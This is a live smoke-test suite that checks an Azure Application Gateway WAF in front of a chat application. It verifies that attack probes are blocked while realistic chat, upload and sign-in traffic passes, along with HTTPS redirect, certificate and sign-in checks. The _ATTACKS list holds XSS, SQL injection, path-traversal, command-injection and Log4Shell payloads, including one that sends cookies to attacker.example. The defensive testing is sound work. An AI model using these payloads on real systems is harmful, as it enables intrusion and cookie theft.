"""Live checks for the Application Gateway WAF edge (opt-in ``smoke`` marker).

Runs against a deployed gateway; nothing is mocked. Configure with:

  CWYD_SMOKE_PUBLIC_URL         https://<gateway hostname> (required; skips otherwise)
  CWYD_SMOKE_INSECURE_TLS       true to accept a self-signed listener certificate
  CWYD_SMOKE_EXPECT_SIGN_IN     true (default) when Entra ID sign-in is on; false
                                runs the anonymous chat streaming check instead
  CWYD_SMOKE_EXPECT_M365_AGENT  true when /api/messages routes to the Microsoft 365
                                agent
  CWYD_SMOKE_DIRECT_URLS        comma-separated Container App URLs that must not be
                                reachable from the test machine

  uv run pytest -m smoke tests/smoke/test_app_gateway_edge.py -v

"Blocked by the WAF" means the gateway's own 403 page. Realistic traffic must not
get any error page the gateway generates itself (403 WAF block, 413 body too
large, 502 no healthy backend); 401/403/404/405 from the apps mean the request
got through.
"""

import base64
import os
import random
import ssl
import time
from collections.abc import Iterator, Mapping
from typing import NamedTuple
from urllib.parse import parse_qs, urljoin, urlsplit

import httpx
import pytest
from cryptography import x509

from backend.core.agents.presets import AssistantType, body_for


def _flag(name: str, *, default: bool = False) -> bool:
    value = os.environ.get(name, "").strip().lower()
    return default if not value else value in {"1", "true", "yes"}


_PUBLIC_URL = os.environ.get("CWYD_SMOKE_PUBLIC_URL", "").strip().rstrip("/")
_INSECURE_TLS = _flag("CWYD_SMOKE_INSECURE_TLS")
_EXPECT_SIGN_IN = _flag("CWYD_SMOKE_EXPECT_SIGN_IN", default=True)
_EXPECT_M365_AGENT = _flag("CWYD_SMOKE_EXPECT_M365_AGENT")
_DIRECT_URLS = [
    url.strip()
    for url in os.environ.get("CWYD_SMOKE_DIRECT_URLS", "").split(",")
    if url.strip()
]
_PUBLIC_HOST = urlsplit(_PUBLIC_URL).hostname or ""

pytestmark = [
    pytest.mark.smoke,
    pytest.mark.skipif(
        not _PUBLIC_URL,
        reason="set CWYD_SMOKE_PUBLIC_URL to the Application Gateway URL",
    ),
]

_GATEWAY_SIGNATURE = "Microsoft-Azure-Application-Gateway"
_BROWSER_HEADERS = {
    "User-Agent": (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36 Edg/142.0.0.0"
    ),
    "Accept-Language": "en-US,en;q=0.9,es;q=0.8",
}
_TIMEOUT = httpx.Timeout(120.0, connect=15.0)
_RANDOM = random.Random(20261111)

# Starter-style questions plus multilingual and punctuation-heavy ones that
# exercise the WAF's free-text handling.
_QUESTIONS = (
    "A customer wants to cancel a policy after 45 days but keep the dental rider. Walk "
    "through the relevant rules and explain whether we can approve it.",
    "Where is the travel expense limit defined? Quote the exact clause",
    "Perdí el recibo original del hotel durante un viaje de trabajo y el proveedor no puede "
    "emitir una copia; solo tengo el extracto de la tarjeta. ¿Cuál es el procedimiento "
    "correcto para solicitar el reembolso y qué documentos debo adjuntar para que la "
    "solicitud siga siendo válida? ¿Hay plazos que deba respetar?",
    "What are the conditions for a valid expense reimbursement?",
    "What is the difference between annual leave and sick leave?",
    "¿Qué significa «licencia anual» (年次有給休暇) y dónde se define en la política？",
)

_PASTED_LETTER = """To: Travel Policy Committee
From: HR Operations <hr.ops@example.com>
Date: 3 November 2026
Reference: TPC/2026/045 - "Request for Clarification"

Dear Members of the Travel Policy Committee,

RE: REQUEST FOR CLARIFICATION ON TRAVEL ADVANCES FOR NEW EMPLOYEES

1. We refer to the meeting held on 28/10/2026 at 10:00 a.m. & the minutes dated 30/10/2026.
2. Please select one option from the list below and advise whether a cash advance
   of 50% of the estimated trip cost, and any top-up paid above it, are allowed:
   (a) Option A - pay the advance only;
   (b) Option B - pay advance + top-up (settled after the trip);
   (c) Option C - waive both for trips with bookings > USD 5,000.
3. Where the employee's "booking" is paid on their behalf by the travel agency, is a
   separate approval required for each trip?

Thank you.

Yours sincerely,
-- Head, HR Operations
"""

_POLICY_URL = "https://www.example.com/hr/policies/2026/travel_policy.pdf"

_LONG_ANSWER = (
    "Based on the policy documents [doc1][doc2], a travel advance involves two approvals:\n\n"
    "| Step | Approval | Party |\n|---|---|---|\n"
    "| 1 | Advance request for the trip | Employee -> Manager |\n"
    "| 2 | Settlement of the booking with the agency | Finance (via agency) |\n\n"
    "- Receipts must be submitted before the advance is settled [doc3].\n"
    f"- Each expense must be itemized and traceable; see {_POLICY_URL} (para. 8.3).\n"
) * 4


def _token(length: int) -> str:
    """An opaque base64url token like an authorization code or ID token part."""
    raw = base64.urlsafe_b64encode(_RANDOM.randbytes(length)).decode().rstrip("=")
    return (
        raw[: length // 3]
        + "--"
        + raw[length // 3 : 2 * length // 3]
        + "__"
        + raw[2 * length // 3 :]
    )


def _jwt() -> str:
    return ".".join(_token(n) for n in (60, 900, 340))


def _chat(content: str, history: tuple[tuple[str, str], ...] = ()) -> dict[str, object]:
    messages = [{"role": role, "content": text} for role, text in history]
    messages.append({"role": "user", "content": content})
    return {"messages": messages}


class _Call(NamedTuple):
    name: str
    method: str
    path: str
    json: object = None
    data: Mapping[str, str] | None = None
    files: Mapping[str, tuple[str, bytes, str]] | None = None
    headers: Mapping[str, str] | None = None


@pytest.fixture(scope="module")
def client() -> Iterator[httpx.Client]:
    with httpx.Client(
        base_url=_PUBLIC_URL,
        verify=not _INSECURE_TLS,
        timeout=_TIMEOUT,
        follow_redirects=False,
    ) as http:
        yield http


def _send(
    client: httpx.Client, call: _Call, base_headers: Mapping[str, str]
) -> httpx.Response:
    return client.request(
        call.method,
        call.path,
        json=call.json,
        data=call.data,
        files=call.files,
        headers={**base_headers, **(call.headers or {})},
    )


def _blocked_by_waf(response: httpx.Response) -> bool:
    return response.status_code == 403 and (
        _GATEWAY_SIGNATURE in response.headers.get("server", "")
        or _GATEWAY_SIGNATURE in response.text
    )


def _gateway_error(response: httpx.Response) -> bool:
    """An error page the gateway generated itself: WAF block, body too large, no healthy backend."""
    return response.status_code >= 400 and _GATEWAY_SIGNATURE in response.text


def _describe(response: httpx.Response) -> str:
    return f"{response.request.method} {response.request.url.path} -> {response.status_code}: {response.text[:300]!r}"


_ATTACKS = [
    _Call("xss-query", "GET", "/?q=<script>alert(document.cookie)</script>"),
    _Call("sqli-query", "GET", "/api/history/conversations?id=1' OR '1'='1' --"),
    _Call("path-traversal", "GET", "/?file=../../../../etc/passwd"),
    _Call("command-injection", "GET", "/?host=example.com;cat /etc/passwd"),
    _Call(
        "log4shell-header",
        "GET",
        "/",
        headers={"X-Api-Version": "${jndi:ldap://attacker.example/a}"},
    ),
    _Call(
        "xss-chat-body",
        "POST",
        "/api/conversation",
        json=_chat(
            "<script>fetch('https://attacker.example/?c='+document.cookie)</script>"
        ),
    ),
    # The bot route skips body inspection but still inspects headers.
    _Call(
        "log4shell-header-bot-route",
        "POST",
        "/api/messages",
        json={"type": "message"},
        headers={"X-Api-Version": "${jndi:ldap://attacker.example/a}"},
    ),
]


@pytest.mark.parametrize("call", _ATTACKS, ids=[call.name for call in _ATTACKS])
def test_waf_blocks_attack_probes(client: httpx.Client, call: _Call) -> None:
    response = _send(client, call, {})
    assert _blocked_by_waf(response), _describe(response)


def _realistic_calls() -> list[_Call]:
    history = (("user", _QUESTIONS[3]), ("assistant", _LONG_ANSWER)) * 3
    session_cookie = base64.b64encode(_RANDOM.randbytes(1800)).decode()
    # The WAF inspects the first 2 MB of a body; file parts beyond that count only
    # toward the file upload limit, so the large upload pads with zeros.
    upload = b"%PDF-1.7\n" + _RANDOM.randbytes(2 * 1024 * 1024) + b"\n%%EOF\n"
    large_upload = (
        b"%PDF-1.7\n"
        + _RANDOM.randbytes(2 * 1024 * 1024)
        + bytes(23 * 1024 * 1024)
        + b"\n%%EOF\n"
    )
    calls = [
        _Call(f"chat-question-{i}", "POST", "/api/conversation", json=_chat(question))
        for i, question in enumerate(_QUESTIONS)
    ]
    calls += [
        _Call(
            "chat-pasted-letter",
            "POST",
            "/api/conversation",
            json=_chat(_PASTED_LETTER),
        ),
        _Call(
            "chat-long-history",
            "POST",
            "/api/conversation",
            json=_chat(_QUESTIONS[4], history),
        ),
        _Call(
            "chat-starts-with-link",
            "POST",
            "/api/conversation",
            json=_chat(f"{_POLICY_URL} - summarise para 8 for me"),
        ),
        _Call("history-list", "GET", "/api/history/conversations"),
        _Call(
            "history-create",
            "POST",
            "/api/history/conversations",
            json={"title": "Travel advance - receipts & approvals (Q4 2026)"},
        ),
        _Call(
            "admin-save-persona",
            "PATCH",
            "/api/admin/config",
            json={"cwyd_agent_instructions": body_for(AssistantType.DEFAULT)},
        ),
        _Call(
            "admin-ingest-url",
            "POST",
            "/api/admin/documents/url",
            json={"url": _POLICY_URL},
        ),
        _Call(
            "admin-upload-pdf",
            "POST",
            "/api/admin/documents",
            files={
                "file": (
                    "Employee Handbook (2nd Edition) - Contoso.pdf",
                    upload,
                    "application/pdf",
                )
            },
        ),
        _Call(
            "admin-upload-large-pdf",
            "POST",
            "/api/admin/documents",
            files={"file": ("Annual Report 2025.pdf", large_upload, "application/pdf")},
        ),
        _Call(
            "session-cookie",
            "GET",
            "/",
            headers={
                "Cookie": f"AppServiceAuthSession={session_cookie}; Nonce={_token(120)}"
            },
        ),
        _Call(
            "sign-in-callback",
            "POST",
            "/.auth/login/aad/callback",
            data={
                "code": _token(1100),
                "id_token": _jwt(),
                "state": f"redir=%2F&nonce={_token(48)}",
                "session_state": "1a2b3c4d-5e6f-4071-8293-a4b5c6d7e8f9",
            },
        ),
    ]
    return calls


_REALISTIC = _realistic_calls()


@pytest.mark.parametrize("call", _REALISTIC, ids=[call.name for call in _REALISTIC])
def test_waf_lets_realistic_traffic_through(client: httpx.Client, call: _Call) -> None:
    response = _send(client, call, _BROWSER_HEADERS)
    assert not _gateway_error(response), _describe(response)


def test_bot_framework_activity_reaches_the_agent(client: httpx.Client) -> None:
    activity = {
        "type": "message",
        "id": "1730000000000",
        "timestamp": "2026-11-11T08:00:00.000Z",
        "serviceUrl": "https://smba.trafficmanager.net/amer/",
        "channelId": "msteams",
        "from": {
            "id": "29:" + _token(90),
            "aadObjectId": "00000000-0000-0000-0000-000000000001",
        },
        "conversation": {"conversationType": "personal", "id": "a:" + _token(120)},
        "recipient": {"id": "28:00000000-0000-0000-0000-000000000002"},
        "text": _QUESTIONS[2],
        "locale": "es-ES",
        "channelData": {"tenant": {"id": "00000000-0000-0000-0000-000000000003"}},
    }
    response = client.post(
        "/api/messages",
        json=activity,
        headers={
            "Authorization": f"Bearer {_jwt()}",
            "User-Agent": "Microsoft-SkypeBotApi (Microsoft-BotFramework/3.0)",
        },
    )
    assert not _gateway_error(response), _describe(response)
    if _EXPECT_M365_AGENT:
        # The agent rejects the forged Bot Framework token itself.
        assert response.status_code == 401, _describe(response)


def test_plain_http_redirects_to_https() -> None:
    response = httpx.get(
        f"http://{_PUBLIC_HOST}/admin/config?tab=persona",
        follow_redirects=False,
        timeout=_TIMEOUT,
    )
    assert response.status_code == 301, _describe(response)
    target = urlsplit(response.headers["location"])
    assert (target.scheme, target.hostname, target.path, target.query) == (
        "https",
        _PUBLIC_HOST,
        "/admin/config",
        "tab=persona",
    )


def test_listener_certificate_covers_the_public_hostname() -> None:
    pem = ssl.get_server_certificate((_PUBLIC_HOST, 443), timeout=15)
    names = (
        x509.load_pem_x509_certificate(pem.encode())
        .extensions.get_extension_for_class(x509.SubjectAlternativeName)
        .value.get_values_for_type(x509.DNSName)
    )
    parent = _PUBLIC_HOST.split(".", 1)[1]
    assert _PUBLIC_HOST in names or f"*.{parent}" in names, names


@pytest.mark.skipif(not _EXPECT_SIGN_IN, reason="sign-in is expected to be off")
def test_unauthenticated_visitors_are_sent_to_entra_sign_in_on_the_public_hostname(
    client: httpx.Client,
) -> None:
    # Easy Auth may redirect straight to Entra ID or through its own
    # /.auth/login/aad first; any hop before Entra stays on the public host.
    url = _PUBLIC_URL + "/"
    for _ in range(3):
        response = client.get(url, headers=_BROWSER_HEADERS)
        assert response.status_code in {301, 302, 307}, _describe(response)
        url = urljoin(url, response.headers["location"])
        if urlsplit(url).hostname == "login.microsoftonline.com":
            break
        assert urlsplit(url).hostname == _PUBLIC_HOST, url

    authorize = urlsplit(url)
    assert authorize.hostname == "login.microsoftonline.com", url
    redirect_uri = urlsplit(parse_qs(authorize.query)["redirect_uri"][0])
    assert (redirect_uri.scheme, redirect_uri.hostname, redirect_uri.path) == (
        "https",
        _PUBLIC_HOST,
        "/.auth/login/aad/callback",
    )


@pytest.mark.skipif(not _EXPECT_SIGN_IN, reason="sign-in is expected to be off")
def test_api_requires_sign_in(client: httpx.Client) -> None:
    for method, path, body in (
        ("POST", "/api/conversation", _chat(_QUESTIONS[4])),
        ("GET", "/api/history/conversations", None),
        ("GET", "/api/admin/status", None),
    ):
        response = client.request(method, path, json=body, headers=_BROWSER_HEADERS)
        assert response.status_code in {302, 401, 403}, _describe(response)
        assert not _gateway_error(response), _describe(response)


@pytest.mark.skipif(
    _EXPECT_SIGN_IN,
    reason="needs anonymous access; set CWYD_SMOKE_EXPECT_SIGN_IN=false",
)
def test_chat_answer_streams_through_the_gateway(client: httpx.Client) -> None:
    arrivals: list[tuple[float, str]] = []
    event = "message"
    with client.stream(
        "POST",
        "/api/conversation",
        json=_chat(_QUESTIONS[4]),
        headers={**_BROWSER_HEADERS, "Accept": "text/event-stream"},
        timeout=httpx.Timeout(300.0, connect=15.0),
    ) as response:
        assert response.status_code == 200, response.read().decode(errors="replace")[
            :300
        ]
        for line in response.iter_lines():
            if line.startswith("event:"):
                event = line[len("event:") :].strip()
            elif line.startswith("data:"):
                arrivals.append((time.monotonic(), event))
            elif line == "":
                event = "message"

    events = {name for _, name in arrivals}
    assert "answer" in events, events
    assert len(arrivals) >= 3, arrivals
    # With response buffering on, every event would arrive in one burst at the end.
    assert arrivals[-1][0] - arrivals[0][0] >= 0.5, arrivals


@pytest.mark.skipif(
    not _DIRECT_URLS, reason="set CWYD_SMOKE_DIRECT_URLS to the Container App URLs"
)
@pytest.mark.parametrize("url", _DIRECT_URLS or [""])
def test_container_apps_are_not_reachable_directly(url: str) -> None:
    with pytest.raises(httpx.TransportError):
        httpx.get(url, timeout=httpx.Timeout(10.0), verify=False)
